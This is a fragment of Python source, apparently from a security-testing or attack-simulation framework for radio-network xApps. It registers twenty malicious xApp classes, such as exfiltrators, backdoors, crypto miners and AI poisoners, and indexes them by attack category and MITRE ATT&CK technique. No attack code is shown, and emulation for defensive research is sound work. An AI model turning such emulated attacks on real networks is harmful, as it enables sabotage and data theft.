            "exfil_batches_total": self._exfil_batches,
        }


# ---------------------------------------------------------------------------
# Module-level registry
# ---------------------------------------------------------------------------

MALICIOUS_XAPP_CLASSES: List[type] = [
    DataExfiltrator,
    ResourceExhauster,
    ControlHijacker,
    SubscriptionBomber,
    ConfigTamperer,
    TrafficRedirector,
    CellSaboteur,
    CryptoMiner,
    Backdoor,
    LateralMover,
    FalseReporter,
    KPIManipulator,
    HandoverDisruptor,
    SliceSaboteur,
    ReplayAttacker,
    PrivilegeEscalator,
    CovertChannel,
    AIPoisoner,
    Masquerader,
    SupplyChainAttacker,
]

MALICIOUS_XAPP_BY_ID: Dict[str, type] = {cls.XAPP_ID: cls for cls in MALICIOUS_XAPP_CLASSES}

# Build attack category index
ATTACK_CATEGORIES: Dict[str, List[type]] = {}
for _cls in MALICIOUS_XAPP_CLASSES:
    _cat = _cls.ATTACK_CATEGORY
    ATTACK_CATEGORIES.setdefault(_cat, []).append(_cls)

# MITRE ATT&CK technique index
MITRE_TECHNIQUES: Dict[str, type] = {
    cls.MITRE_TECHNIQUE: cls for cls in MALICIOUS_XAPP_CLASSES
}
